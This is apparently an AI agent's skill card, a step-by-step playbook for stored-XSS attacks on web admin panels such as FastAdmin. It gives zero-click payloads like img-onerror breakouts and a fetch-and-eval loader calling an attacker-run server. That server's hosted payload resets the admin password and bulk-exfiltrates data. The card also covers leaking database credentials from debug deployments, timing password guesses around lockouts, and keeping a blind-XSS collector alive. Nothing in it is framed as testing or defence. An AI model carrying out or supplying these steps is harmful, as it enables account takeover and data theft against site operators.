---
name: admin-panel-render-sink-xss
aliases: ["后台列表把我的输入渲染出来", "后台回显我填的内容", "后台页面直接输出我的字段", "后台详情页把我输入当html", "管理后台渲染我的数据会弹窗吗"]
description: Use when an admin panel renders attacker-controlled fields.
---

# Admin panel render-sink XSS

## When to use

- You have a stored-XSS primitive but every "click the image/file" lure is weak.
- An admin panel (FastAdmin, Laravel-admin, layui, element-admin, iview) shows user data in a table.
- You can influence a field indirectly: login IP / join IP via `X-Forwarded-For`, upload filename,
  avatar URL, `site`/`baseUrl` metadata, remark fields.
- You need a **zero-click** trigger because the operator is asleep or rarely clicks.

## Procedure

0. **Sweep adjacent ports for a second copy of the panel.** Test/QA deploys often run the same app
   with `app_debug=1`, no WAF, and the same database; their error pages leak env (DB/Redis creds) and
   controller source. A port with the same login page but different behaviour is worth more than a
   password list.
1. **Pull the panel's frontend code without auth.** Admin SPAs ship their table config publicly:
   - FastAdmin: `/assets/js/backend/<controller path>.js`, `/assets/js/require-table.js`
   - layui/element-admin: `/static/js/**`, `app.<hash>.js`
   - Otherwise: search page source for `formatter`, `columns`, `render`.
2. **Classify every formatter that concatenates the raw value into HTML.** Look for `' + value + '` in:
   - `search`-type: `title="...'+v+'"`, `data-value="'+v+'"`, link text `>'+v+'<'` — raw in three places;
     the text is a real element sink, so `<img onerror>` there fires on render.
   - `url`-type: `<input value="'+v+'">` + `<a href="'+v+'" target="_blank">` — quotes allow attribute
     injection; a bare `javascript:` href is blocked by current Chrome when `target=_blank`, but the
     `"><img src=x onerror=...>` breakout of the `value` attribute is **zero-click on grid render** —
     prefer it over any click lure.
   - `image`-type: `<img src="'+v+'">` — attribute injection only if you control the value; clicking
     opens a lightbox that re-renders as `<img>`, so uploaded SVG/HTML does **not** execute there.
   - **No formatter** = the grid inserts `.html(value)` → raw HTML cell.
3. **Find a field the backend writes from your input.** Best: request metadata the app persists
   automatically (login IP from XFF, user agent, referer, filename, site/baseUrl). Second best: any
   field you can write through a normal API and the admin list displays.
4. **Prove the write before building the payload.** Log in / submit with a marker string, then re-read
   the field wherever the app echoes it. If no echo path exists, treat it as blind and stage several
   trigger styles at once instead of betting on one.
4b. **Prove the render before planting.** Reproduce the formatter DOM in a `data:text/html` page
   (`<input value="PAYLOAD">`), open it in a headless browser, and require a hit on the payload
   server. A breakout that does not fire locally will not fire in the admin grid.
5. **Plant several trigger styles across many rows:** `<img src=x onerror=...>` (load),
   `<svg onload=...>` (load), `" autofocus onfocus="..."` (focus on insert), `" onmouseover="..."`
   (hover), and a `javascript:` href where the formatter allows it.
6. **Keep the payload a short loader**, e.g.
   `javascript:fetch('//LH:PORT/p').then(r=>r.text()).then(eval)` or
   `<img src=x onerror="fetch('//LH:PORT/p').then(r=>r.text()).then(eval)">`.
   Serve the real payload at `/p` with `Access-Control-Allow-Origin: *`
   (`scripts/xss_payload_server.py`). The hosted payload does the high-value admin action **first**
   (password reset + clear `loginfailure`), then bulk exfil — a password change can end the session.
7. **Get the admin to load a list you control.** Newest-first grids put freshly updated accounts on
   page 1; records the admin must review (pending KYC applicant, withdrawal, comment queue) are
   guaranteed to be opened. Update every account you own so any of them triggers.

## Pitfalls

- **现代 SPA 的默认插值会转义：字段无过滤 ≠ XSS 可触发。** Vue `{{ v }}`、React `{v}`、Element Plus 默认 slot 都是文本节点，`<img src=x onerror=...>` 原样入库也只会被当字面量显示。埋之前先在管理端 bundle 里搜该字段的渲染方式——`v-html` / `dangerouslySetInnerHTML` / `innerHTML` / `x-html` 才是 sink；`{{ }}` / `{ }` / `:label` / `formatter` 返回字符串都不执行。先把 sink 定下来再铺量，否则铺一百个面也是零触发。
- **批量铺面的前提是渲染 sink 已证实。** 行数、账号数、字段数都不构成触发概率，只有「这个字段在管理端被当 HTML 插入」才构成。未证实前先把精力放在读管理端表格/详情页的渲染代码上，而不是堆账号。
- **Table image cells do not execute SVG.** FastAdmin's image formatter opens `Layer.photos`, which
  renders `<img>`; `<img>`-embedded SVG never runs scripts. Only direct document navigation runs it.
- **A previously working payload that suddenly returns a generic validation error means the server
  changed, not your payload.** Re-baseline with the exact request that succeeded before; if it now
  fails too, the operator patched the endpoint — pivot to already-staged vectors.
- **A "please log in" on an endpoint you just authenticated usually means a rotated token.** Some
  apps invalidate old tokens on every login; log in once per flow and reuse that token.
- **Blanket auth walls defeat action-name oracles.** When every action returns the same
  "complete verification / please log in", the base controller answers before dispatch; switch to an
  account or state that clears the wall before enumerating.
- **Edge XFF validation kills the loginip sink.** A WAF that parses `X-Forwarded-For` as an IP
  (btwaf does) resets the connection on non-IP values, so HTML never reaches `fa_user.loginip`. Probe
  with `1.2.3.4, <payload>` first; if it resets, drop that sink and use a field the app writes
  verbatim (`site`, remark, filename).
- **`javascript:` hrefs with `target="_blank"` are blocked by current Chrome** — do not bet the
  campaign on that form; prefer attribute injection into a same-page element or a raw-HTML cell.
- **One-shot password windows.** When a lock is row-based with a 24h window, a wrong password after
  expiry re-locks immediately: you get **one** attempt, not a list. Order guesses by real leaked
  secrets first (DB/redis/service passwords), not by dictionary popularity.
- **Origin mismatch wastes a planted payload.** A lure that executes on a different origin than the
  panel (raw IP vs CDN domain) carries no admin session, so its same-origin `/master.php` fetches
  fail silently. Plant in a field the panel itself renders and confirm which host the admin uses.
- **Verify the collector before you plant.** A blind-XSS watcher that was killed earlier is a dead
  campaign: check the listening socket and log offset first, then add a cron watchdog that prints
  only when rows land (empty stdout sends nothing).

## References

- `references/fastadmin-backend-internals.md` — FastAdmin 1.3.4 formatter source, admin lock math,
  public JS paths, upload whitelist, XFF→loginip chain, GA gate internals, second-deployment pivot.
- `scripts/xss_payload_server.py` — CORS payload server serving `/p` and logging every hit.

---

## 脚本清单

本卡自带 1 个脚本（`scripts/` 目录），全部可 `-h` / `--help` 查看参数。

| 文件 | 用途 |
|---|---|
| `xss_payload_server.py` | CORS payload server for javascript:-loader XSS. |

```bash
cd /root/.hermes/skills/security/admin-panel-render-sink-xss/scripts
for f in *.py *.sh; do [ -e "$f" ] || continue; echo "=== $f"; head -3 "$f" | sed -n "/^#/p" | head -2; done
```
